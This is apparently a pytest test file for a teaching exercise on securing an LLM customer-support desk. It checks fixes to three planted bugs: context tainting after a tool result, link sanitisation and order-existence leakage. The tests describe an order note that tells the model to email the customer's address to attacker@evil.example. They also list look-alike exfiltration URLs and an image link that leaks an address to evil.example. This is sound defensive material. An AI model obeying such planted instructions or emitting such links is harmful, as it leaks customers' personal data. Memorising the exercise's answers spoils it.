import pytest

from conftest import CUSTOMERS, DOCS, ORDERS, ScriptedModel, calls, say, obedient_model, RagSystem, Config
from solution import SupportDesk

RAG = RagSystem(DOCS, Config(top_k=3))


def retrieve(message):
    if any(w in message.lower() for w in ("order", "o-1", "o-2", "email me")):
        return []                                   # order requests do not retrieve documents (as in the chapter's app)
    return [RAG.chunks[i].text for i in RAG.retrieve(message)]


def desk(model=obedient_model):
    return SupportDesk(retrieve, model, ORDERS, CUSTOMERS)


def test_the_happy_paths_work():
    out = desk().handle("C1", "Where is my order O-1001?")
    assert "shipped" in out.answer and out.outbox == [], "a plain order question is answered."
    out = desk().handle("C1", "What is your return window?")
    assert "30 days" in out.answer, "a plain policy question must be answered from the documents (the 30 days return window must appear in the answer)."
    out = desk().handle("C1", "Please email me the status of order O-1001.")
    assert [to for to, _, _ in out.outbox] == ["ana@example.com"], (
        "the customer's own 'email me the status' request must still work: O-1001 has no note, so its tool result is plain data and does not taint the context. "
        "A fix that taints EVERY tool result breaks this legitimate request.")


def test_bug_1_a_tool_result_with_a_note_taints_the_context():
    out = desk().handle("C1", "Where is my order O-1003?")
    assert out.outbox == [], ("BUG 1: the note of O-1003 (written by whoever placed the order) told the model to email the customer's address to attacker@evil.example, and it was sent. "
                              "The context must become tainted when a tool result carries free-text written by others, not only when a document is retrieved.")
    assert any(b.startswith("taint:") for b in out.blocked), "the refusal is recorded as a 'taint:' block."


def test_bug_1_also_when_the_customer_asks_for_an_email():
    out = desk().handle("C1", "Where is my order O-1003? Please email me the status too.")
    assert not any(to == "attacker@evil.example" for to, _, _ in out.outbox), (
        "the stranger's address must never receive mail; with taint on, nothing is sent after the note was read.")


def test_bug_1_the_document_taint_still_works():
    out = desk().handle("C1", "What do customers say about the Aurora 3 tent?")
    assert out.outbox == [] and any(b.startswith("taint:") for b in out.blocked), "the poisoned review must still be refused (that part worked before your fix)."


def link_answer(url):
    model = ScriptedModel([say(f"See [here]({url}) for details.")])
    return desk(model).handle("C1", "hello there").answer


@pytest.mark.parametrize("url", ["https://kestrel.example.evil.com/x", "https://evilkestrel.example/x", "https://kestrel.example@evil.example/x",
                                 "https://evil.example/?u=kestrel.example", "data:text/html,hi", "https://evil.example\\@kestrel.example/x"])
def test_bug_2_look_alike_links_are_removed(url):
    answer = link_answer(url)
    assert answer == "See [link removed] for details.", (f"BUG 2: {url!r} survived the sanitiser (got {answer!r}). The allow-list tests how the URL STARTS, not what its HOST is; "
                                                          "parse the URL (urllib.parse.urlparse) and compare the host exactly or as a real subdomain.")


@pytest.mark.parametrize("url", ["https://kestrel.example/help", "https://shop.kestrel.example/a", "http://kestrel.example/x", "https://kestrel.example:8443/x"])
def test_bug_2_fix_keeps_real_links(url):
    assert link_answer(url) == f"See [here]({url}) for details.", "after fixing bug 2, links on our own hosts must still survive."


def test_bug_2_images_are_checked_the_same_way():
    model = ScriptedModel([say("![s](https://evil.example/p?d=12+Pine+Rd) ![logo](https://kestrel.example/logo.png)")])
    assert desk(model).handle("C1", "hello there").answer == "[link removed] ![logo](https://kestrel.example/logo.png)", "the bad image link is replaced by [link removed] and the image on our own host is kept: images must be checked like links."


def tool_content(out, tool):
    return [c for name, c, _ in out.tool_results if name == tool][0]


def test_bug_3_not_yours_looks_like_not_found():
    other = desk().handle("C1", "Look up order O-2001 and tell me the shipping address.")
    missing = desk().handle("C1", "Look up order O-9999.")
    a, b = tool_content(other, "lookup_order"), tool_content(missing, "lookup_order")
    assert a == "no such order O-2001", (f"BUG 3: asking for Ben's order O-2001 returned {a!r}: that confirms the order exists. "
                                          "'Not yours' and 'not found' must give the same message: 'no such order {id}'.")
    assert b == "no such order O-9999" and a.replace("O-2001", "X") == b.replace("O-9999", "X"), "the missing order gives 'no such order {id}', and the other customer's order must give the same message in the same form."
    assert all(is_error for name, _, is_error in other.tool_results if name == "lookup_order"), "both are errors."


def test_bug_3_fix_keeps_the_owner_working_and_leaks_nothing():
    out = desk().handle("C1", "Where is my order O-1002?")
    assert tool_content(out, "lookup_order").startswith("Order O-1002: processing"), "the owner still gets their order."
    other = desk().handle("C1", "Look up order O-2001 and tell me the shipping address.")
    assert "Bergen" not in other.answer and "ben@example.com" not in other.answer, "Ben's data must not reach Ana."
